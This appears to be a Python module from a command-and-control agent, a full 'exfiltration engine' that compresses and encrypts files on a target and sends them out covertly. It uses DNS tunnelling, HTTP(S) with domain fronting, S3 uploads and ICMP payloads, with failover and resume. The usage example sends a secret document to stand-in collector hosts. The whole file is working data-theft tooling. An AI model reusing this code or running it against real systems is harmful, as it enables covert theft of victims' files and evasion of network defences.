"""
Exfiltration Engine - Real data exfiltration with multiple channels.
Features: streaming AES-GCM, zstd compression, checkpoint/resume, failover, domain fronting.
"""
import asyncio
import base64
import hashlib
import json
import os
import struct
import time
import zlib
from abc import ABC, abstractmethod
from pathlib import Path
from typing import Any, Dict, List, Optional, AsyncGenerator

import aiohttp

try:
    from agent.core.fronting import DomainFronting
except ImportError:
    DomainFronting = None

from pathlib import Path
from ._shared import run_cmd


# ==================== CONSTANTS ====================

EXFIL_STATE_DIR = Path.home() / ".local" / "share" / "c2" / ".exfil_state"
EXFIL_STATE_DIR.mkdir(parents=True, exist_ok=True)

CHUNK_SIZE_DEFAULT = 256 * 1024        # 256 KiB per chunk
MAX_CHUNK_SIZE = 4 * 1024 * 1024       # 4 MiB max
PROGRESS_INTERVAL = 10                 # progress callback every N chunks
STATE_FILE_SUFFIX = ".exfil_state.json"


# ==================== EXCEPTIONS ====================

class ExfilError(Exception):
    pass


class ChannelError(ExfilError):
    pass


class CheckpointError(ExfilError):
    pass


# ==================== CRYPTO / STREAMING ====================

class StreamCrypto:
    """AES-256-GCM streaming encryption/decryption with chunked auth."""

    def __init__(self, key: bytes, nonce_prefix: bytes = None):
        """
        key: 32 bytes (AES-256)
        nonce_prefix: 8 bytes (we append 4-byte chunk counter = 12-byte nonce)
        """
        if len(key) != 32:
            raise ValueError("Key must be 32 bytes for AES-256")
        self.key = key
        self.nonce_prefix = nonce_prefix or os.urandom(8)
        self.chunk_counter = 0

    def _next_nonce(self) -> bytes:
        """8-byte prefix + 4-byte big-endian counter = 12-byte nonce."""
        nonce = self.nonce_prefix + self.chunk_counter.to_bytes(4, "big")
        self.chunk_counter += 1
        return nonce

    def encrypt_chunk(self, plaintext: bytes) -> Dict[str, bytes]:
        """Encrypt one chunk. Returns dict with nonce, ciphertext, tag."""
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        nonce = self._next_nonce()
        cipher = Cipher(algorithms.AES(self.key), modes.GCM(nonce))
        encryptor = cipher.encryptor()
        ciphertext = encryptor.update(plaintext) + encryptor.finalize()
        return {"nonce": nonce, "ciphertext": ciphertext, "tag": encryptor.tag}

    def decrypt_chunk(self, nonce: bytes, ciphertext: bytes, tag: bytes) -> bytes:
        """Decrypt one chunk."""
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        cipher = Cipher(algorithms.AES(self.key), modes.GCM(nonce, tag))
        decryptor = cipher.decryptor()
        return decryptor.update(ciphertext) + decryptor.finalize()


def derive_key(password: str, salt: bytes = None) -> tuple[bytes, bytes]:
    """PBKDF2-HMAC-SHA256 → 32-byte key. Returns (key, salt)."""
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    from cryptography.hazmat.primitives import hashes
    salt = salt or os.urandom(16)
    kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=200_000)
    return kdf.derive(password.encode()), salt


# ==================== COMPRESSION ====================

def compress_data(data: bytes, algorithm: str = "zstd") -> bytes:
    if algorithm == "zstd":
        try:
            import zstandard as zstd
            cctx = zstd.ZstdCompressor(level=3)
            return cctx.compress(data)
        except ImportError:
            algorithm = "zlib"
    if algorithm == "zlib":
        return zlib.compress(data, level=3)
    return data  # "none"


def decompress_data(data: bytes, algorithm: str = "zstd") -> bytes:
    if algorithm == "zstd":
        try:
            import zstandard as zstd
            dctx = zstd.ZstdDecompressor()
            return dctx.decompress(data)
        except ImportError:
            algorithm = "zlib"
    if algorithm == "zlib":
        return zlib.decompress(data)
    return data


# ==================== CHECKPOINT / RESUME ====================

class ExfilCheckpoint:
    """Manages checkpoint state for resume capability."""

    def __init__(self, file_id: str):
        self.file_id = file_id
        self.state_path = EXFIL_STATE_DIR / f"{file_id}{STATE_FILE_SUFFIX}"
        self.data: Dict[str, Any] = {
            "file_id": file_id,
            "created": time.time(),
            "updated": time.time(),
            "total_chunks": 0,
            "completed_chunks": [],
            "failed_chunks": [],
            "channel": "",
            "config": {},
        }

    def load(self) -> bool:
        if self.state_path.exists():
            try:
                self.data = json.loads(self.state_path.read_text())
                return True
            except Exception:
                return False
        return False

    def save(self):
        self.data["updated"] = time.time()
        self.state_path.write_text(json.dumps(self.data, separators=(",", ":")))

    def mark_completed(self, chunk_id: int):
        if chunk_id not in self.data["completed_chunks"]:
            self.data["completed_chunks"].append(chunk_id)
            self.save()

    def mark_failed(self, chunk_id: int):
        if chunk_id not in self.data["failed_chunks"]:
            self.data["failed_chunks"].append(chunk_id)
            self.save()

    def is_completed(self, chunk_id: int) -> bool:
        return chunk_id in self.data["completed_chunks"]

    def get_pending(self, total_chunks: int) -> List[int]:
        return [i for i in range(total_chunks) if not self.is_completed(i)]

    def cleanup(self):
        if self.state_path.exists():
            self.state_path.unlink(missing_ok=True)


# ==================== CHANNEL ABSTRACTION ====================

class ExfilChannel(ABC):
    """Base class for exfiltration channels."""

    def __init__(self, name: str, config: Dict[str, Any]):
        self.name = name
        self.config = config
        self._session: Optional[aiohttp.ClientSession] = None

    @abstractmethod
    async def verify(self) -> bool:
        """Test if channel is reachable."""
        pass

    @abstractmethod
    async def send_chunk(self, chunk_id: int, data: bytes, meta: Dict[str, Any]) -> bool:
        """Send a single encrypted+compressed chunk. Returns True on success."""
        pass

    @abstractmethod
    async def close(self):
        pass

    async def _get_session(self) -> aiohttp.ClientSession:
        if self._session is None or self._session.closed:
            timeout = aiohttp.ClientTimeout(total=self.config.get("timeout", 30))
            self._session = aiohttp.ClientSession(timeout=timeout)
        return self._session

    async def close(self):
        if self._session and not self._session.closed:
            await self._session.close()
        self._session = None


# ==================== DNS CHANNEL ====================

class DNSChannel(ExfilChannel):
    """DNS exfiltration via TXT records (base32, label fragmentation)."""

    def __init__(self, config: Dict[str, Any]):
        super().__init__("dns", config)
        self.domain = config["domain"]
        self.nameserver = config.get("nameserver", "8.8.8.8")
        self.chunk_size = min(config.get("chunk_size", 200), 200)  # DNS label limit

    async def verify(self) -> bool:
        try:
            import dns.resolver
            resolver = dns.resolver.Resolver()
            resolver.nameservers = [self.nameserver]
            resolver.timeout = 5
            resolver.lifetime = 5
            await asyncio.to_thread(resolver.resolve, f"test.{self.domain}", "TXT")
            return True
        except Exception:
            return False

    async def send_chunk(self, chunk_id: int, data: bytes, meta: Dict[str, Any]) -> bool:
        try:
            import dns.resolver
            import dns.message
            import dns.query
            import dns.rdatatype

            # base32 encode (DNS-safe, no padding)
            encoded = base64.b32encode(data).decode().rstrip("=")
            # split into 63-char labels
            labels = [encoded[i:i+63] for i in range(0, len(encoded), 63)]
            # prefix: 4-hex chunk_id + sequence
            subdomain = f"{chunk_id:04x}." + ".".join(labels) + f".{self.domain}"

            resolver = dns.resolver.Resolver()
            resolver.nameservers = [self.nameserver]
            resolver.timeout = 10
            resolver.lifetime = 10

            msg = dns.message.make_query(subdomain, dns.rdatatype.TXT)
            await asyncio.to_thread(dns.query.udp, msg, self.nameserver, timeout=10)
            return True
        except Exception:
            return False


# ==================== HTTP/HTTPS CHANNEL ====================

class HTTPChannel(ExfilChannel):
    """HTTP/HTTPS exfiltration with optional domain fronting."""

    def __init__(self, config: Dict[str, Any]):
        super().__init__("http", config)
        self.url = config["url"]
        self.method = config.get("method", "POST").upper()
        self.headers = config.get("headers", {})

        # Domain fronting configuration
        fronting_config = config.get("fronting")
        self.fronting: Optional[DomainFronting] = None
        if fronting_config and DomainFronting:
            self.fronting = DomainFronting(
                front_domain=fronting_config["front_domain"],
                origin_host=fronting_config["origin_host"],
                cdn_type=fronting_config.get("cdn_type", "cloudflare"),
            )

    async def verify(self) -> bool:
        try:
            session = await self._get_session()
            async with session.request("HEAD", self.url, headers=self.headers) as resp:
                return resp.status < 500
        except Exception:
            return False

    async def send_chunk(self, chunk_id: int, data: bytes, meta: Dict[str, Any]) -> bool:
        try:
            session = await self._get_session()
            payload = {
                "chunk_id": chunk_id,
                "data_b64": base64.b64encode(data).decode(),
                "total_chunks": meta.get("total_chunks"),
                "file_id": meta.get("file_id"),
                "checksum": meta.get("chunk_checksum"),
            }
            headers = {**self.headers, "Content-Type": "application/json"}

            # Apply domain fronting if configured
            request_url = self.url
            request_headers = headers
            if self.fronting:
                request_url, request_headers = self.fronting.prepare_request(self.url, headers)

            async with session.request(self.method, request_url, json=payload, headers=request_headers) as resp:
                return resp.status < 400
        except Exception:
            return False


# ==================== S3 CHANNEL ====================

class S3Channel(ExfilChannel):
    """AWS S3 multipart upload (streaming, no local temp files)."""

    def __init__(self, config: Dict[str, Any]):
        super().__init__("s3", config)
        self.bucket = config["bucket"]
        self.key_prefix = config.get("key_prefix", "exfil/")
        self.region = config.get("region", "us-east-1")
        self._s3_client = None

    def _get_client(self):
        if self._s3_client is None:
            try:
                import boto3
            except ImportError:
                raise ChannelError("boto3 not installed")
            self._s3_client = boto3.client(
                "s3",
                region_name=self.region,
                aws_access_key_id=self.config.get("access_key"),
                aws_secret_access_key=self.config.get("secret_key"),
            )
        return self._s3_client

    async def verify(self) -> bool:
        try:
            client = self._get_client()
            await asyncio.to_thread(client.head_bucket, Bucket=self.bucket)
            return True
        except Exception:
            return False

    async def send_chunk(self, chunk_id: int, data: bytes, meta: Dict[str, Any]) -> bool:
        try:
            client = self._get_client()
            key = f"{self.key_prefix}{meta['file_id']}/chunk_{chunk_id:06d}.bin"
            await asyncio.to_thread(
                client.put_object, Bucket=self.bucket, Key=key, Body=data
            )
            return True
        except Exception:
            return False

    async def close(self):
        self._s3_client = None
        await super().close()


# ==================== ICMP CHANNEL (requires root) ====================

class ICMPChannel(ExfilChannel):
    """ICMP exfiltration (echo request with data payload). Requires root/raw socket."""

    def __init__(self, config: Dict[str, Any]):
        super().__init__("icmp", config)
        self.target = config.get("target", "8.8.8.8")
        self.chunk_size = min(config.get("chunk_size", 56), 56)  # max ICMP data

    async def verify(self) -> bool:
        if os.geteuid() != 0:
            return False
        return True

    async def send_chunk(self, chunk_id: int, data: bytes, meta: Dict[str, Any]) -> bool:
        if os.geteuid() != 0:
            return False
        try:
            import socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            sock.settimeout(2)

            # Truncate to max ICMP payload
            payload = data[:self.chunk_size]
            icmp_id = os.getpid() & 0xFFFF
            icmp_seq = chunk_id & 0xFFFF

            # Build ICMP echo request
            header = struct.pack("!BBHHH", 8, 0, 0, icmp_id, icmp_seq)
            # Calculate checksum
            packet = header + payload
            checksum = 0
            for i in range(0, len(packet), 2):
                word = (packet[i] << 8) + (packet[i+1] if i+1 < len(packet) else 0)
                checksum += word
            checksum = (checksum >> 16) + (checksum & 0xFFFF)
            checksum = ~checksum & 0xFFFF
            header = struct.pack("!BBHHH", 8, 0, checksum, icmp_id, icmp_seq)
            packet = header + payload

            sock.sendto(packet, (self.target, 1))
            sock.recv(1024)
            sock.close()
            return True
        except Exception:
            return False


# ==================== CHANNEL FACTORY ====================

class ChannelFactory:
    """Creates channels from config."""

    _CHANNELS = {
        "dns": DNSChannel,
        "http": HTTPChannel,
        "https": HTTPChannel,
        "s3": S3Channel,
        "icmp": ICMPChannel,
    }

    @classmethod
    def create(cls, channel_type: str, config: Dict[str, Any]) -> ExfilChannel:
        channel_type = channel_type.lower()
        if channel_type not in cls._CHANNELS:
            raise ChannelError(f"Unknown channel type: {channel_type}")
        return cls._CHANNELS[channel_type](config)

    @classmethod
    def register(cls, name: str, channel_class: type):
        cls._CHANNELS[name.lower()] = channel_class


# ==================== EXFIL ENGINE ====================

class ExfilEngine:
    """
    Main exfiltration engine.

    Usage:
        engine = ExfilEngine()
        engine.add_channel("dns", {"domain": "exfil.example.com"})
        engine.add_channel("https", {"url": "https://collector.example.com/upload"})

        result = await engine.exfiltrate(
            file_path="/path/to/secret.docx",
            password="strong-passphrase",
            progress_cb=lambda p: print(f"{p['percent']:.1f}%")
        )
    """

    def __init__(
        self,
        chunk_size: int = CHUNK_SIZE_DEFAULT,
        compression: str = "zstd",
        encryption: str = "aes256-gcm",
        max_concurrent_chunks: int = 3,
        failover: bool = True,
    ):
        self.chunk_size = min(max(chunk_size, 1024), MAX_CHUNK_SIZE)
        self.compression = compression
        self.encryption = encryption
        self.max_concurrent = max_concurrent_chunks
        self.failover = failover
        self.channels: List[ExfilChannel] = []
        self._progress_cb: Optional[callable] = None

    def add_channel(self, channel_type: str, config: Dict[str, Any]) -> "ExfilEngine":
        """Add a channel (will be tried in order, with failover if enabled)."""
        channel = ChannelFactory.create(channel_type, config)
        self.channels.append(channel)
        return self

    def set_progress_callback(self, cb: callable):
        self._progress_cb = cb
        return self

    async def _verify_channels(self) -> List[ExfilChannel]:
        """Verify all channels, return only working ones."""
        working = []
        for ch in self.channels:
            if await ch.verify():
                working.append(ch)
            else:
                print(f"[exfil] Channel {ch.name} verification failed")
        return working

    async def _prepare_file(self, file_path: Path, password: str) -> AsyncGenerator[Dict[str, Any], None]:
        """Stream file: read → compress → encrypt → yield chunks with metadata."""
        file_id = hashlib.sha256(file_path.read_bytes()[:1024]).hexdigest()[:16]
        file_size = file_path.stat().st_size
        total_chunks = (file_size + self.chunk_size - 1) // self.chunk_size

        # Derive encryption key
        key, salt = derive_key(password)
        crypto = StreamCrypto(key)

        # Yield header chunk (chunk_id = -1)
        header = {
            "file_id": file_id,
            "file_name": file_path.name,
            "file_size": file_size,
            "total_chunks": total_chunks,
            "chunk_size": self.chunk_size,
            "compression": self.compression,
            "encryption": self.encryption,
            "salt_b64": base64.b64encode(salt).decode(),
            "nonce_prefix_b64": base64.b64encode(crypto.nonce_prefix).decode(),
        }
        yield {"chunk_id": -1, "data": json.dumps(header).encode(), "is_header": True, "meta": header}

        # Stream file chunks
        with file_path.open("rb") as f:
            chunk_id = 0
            while True:
                raw = f.read(self.chunk_size)
                if not raw:
                    break

                # Compress
                compressed = compress_data(raw, self.compression)

                # Encrypt
                enc = crypto.encrypt_chunk(compressed)
                chunk_data = enc["nonce"] + enc["tag"] + enc["ciphertext"]

                # Chunk checksum for integrity
                chunk_checksum = hashlib.sha256(chunk_data).hexdigest()

                meta = {
                    "file_id": file_id,
                    "total_chunks": total_chunks,
                    "chunk_checksum": chunk_checksum,
                    "original_size": len(raw),
                    "compressed_size": len(compressed),
                }

                yield {
                    "chunk_id": chunk_id,
                    "data": chunk_data,
                    "is_header": False,
                    "meta": meta,
                }
                chunk_id += 1

    async def _send_chunk_with_retry(
        self,
        channels: List[ExfilChannel],
        chunk: Dict[str, Any],
        checkpoint: ExfilCheckpoint,
    ) -> bool:
        """Try sending chunk through channels with failover."""
        chunk_id = chunk["chunk_id"]
        data = chunk["data"]
        meta = chunk["meta"]

        for ch in channels:
            if await ch.send_chunk(chunk_id, data, meta):
                checkpoint.mark_completed(chunk_id)
                return True
            if not self.failover:
                break

        checkpoint.mark_failed(chunk_id)
        return False

    async def exfiltrate(
        self,
        file_path: str,
        password: str,
        resume: bool = True,
        progress_cb: callable = None,
    ) -> Dict[str, Any]:
        """
        Exfiltrate a file.

        Args:
            file_path: Path to file (any accessible path on target)
            password: Encryption passphrase
            resume: If True, resume from checkpoint
            progress_cb: Callback(dict) with progress info

        Returns:
            Dict with success, stats, or error.
        """
        path = Path(file_path).expanduser().resolve()
        if not path.is_file():
            return {"success": False, "error": f"File not found: {file_path}"}

        file_id = hashlib.sha256(path.read_bytes()[:1024]).hexdigest()[:16]
        checkpoint = ExfilCheckpoint(file_id)

        # Resume logic
        if resume and checkpoint.load():
            if checkpoint.data.get("total_chunks", 0) == 0:
                # Corrupted state
                checkpoint.cleanup()
                resume = False
        else:
            resume = False

        # Verify channels
        working_channels = await self._verify_channels()
        if not working_channels:
            return {"success": False, "error": "No working channels available"}

        # Initialize checkpoint if fresh
        if not resume:
            # We need total_chunks first - do a dry run to count
            total_chunks = 0
            async for _ in self._prepare_file(path, password):
                total_chunks += 1
            checkpoint.data["total_chunks"] = total_chunks - 1  # -1 for header
            checkpoint.data["channel"] = working_channels[0].name
            checkpoint.data["config"] = {
                "chunk_size": self.chunk_size,
                "compression": self.compression,
                "encryption": self.encryption,
            }
            checkpoint.save()

        total_chunks = checkpoint.data["total_chunks"]
        pending = checkpoint.get_pending(total_chunks)

        if not pending:
            checkpoint.cleanup()
            return {"success": True, "file_id": file_id, "chunks_sent": total_chunks, "resumed": True}

        # Progress tracking
        sent = len(checkpoint.data["completed_chunks"])
        start_time = time.monotonic()

        async def report_progress():
            if self._progress_cb or progress_cb:
                elapsed = time.monotonic() - start_time
                pct = (sent / total_chunks) * 100 if total_chunks else 100
                data = {
                    "file_id": file_id,
                    "file_name": path.name,
                    "chunks_sent": sent,
                    "chunks_total": total_chunks,
                    "chunks_failed": len(checkpoint.data["failed_chunks"]),
                    "percent": pct,
                    "elapsed_sec": round(elapsed, 1),
                    "rate_chunks_sec": round(sent / elapsed, 2) if elapsed > 0 else 0,
                }
                if self._progress_cb:
                    self._progress_cb(data)
                if progress_cb:
                    progress_cb(data)

        # Semaphore for concurrency control
        sem = asyncio.Semaphore(self.max_concurrent)

        async def send_one(chunk_id: int):
            nonlocal sent
            async with sem:
                # Re-generate chunk (streaming)
                async for chunk in self._prepare_file(path, password):
                    if chunk["chunk_id"] == chunk_id:
                        success = await self._send_chunk_with_retry(working_channels, chunk, checkpoint)
                        if success:
                            sent += 1
                            await report_progress()
                        return success
                return False

        # Send pending chunks
        tasks = [send_one(cid) for cid in pending]
        results = await asyncio.gather(*tasks, return_exceptions=True)

        # Final report
        await report_progress()
        success_count = sum(1 for r in results if r is True)
        failed_count = sum(1 for r in results if r is not True)

        # Cleanup channels
        for ch in working_channels:
            await ch.close()

        if failed_count == 0:
            checkpoint.cleanup()
            return {
                "success": True,
                "file_id": file_id,
                "file_name": path.name,
                "chunks_sent": success_count,
                "chunks_total": total_chunks,
                "bytes_sent": path.stat().st_size,
                "elapsed_sec": round(time.monotonic() - start_time, 1),
            }
        else:
            return {
                "success": False,
                "error": f"{failed_count} chunks failed",
                "file_id": file_id,
                "chunks_sent": success_count,
                "chunks_total": total_chunks,
                "checkpoint": str(checkpoint.state_path),
                "note": "Run again with resume=True to retry failed chunks",
            }


# ==================== HIGH-LEVEL HELPER ====================

async def exfiltrate_file(
    file_path: str,
    password: str,
    channels: List[Dict[str, Any]],
    **kwargs
) -> Dict[str, Any]:
    """One-liner exfiltration."""
    engine = ExfilEngine(**{k: v for k, v in kwargs.items() if k in
        ("chunk_size", "compression", "encryption", "max_concurrent_chunks", "failover")})
    for ch in channels:
        engine.add_channel(ch["type"], ch["config"])
    return await engine.exfiltrate(file_path, password, **{k: v for k, v in kwargs.items()
        if k in ("resume", "progress_cb")})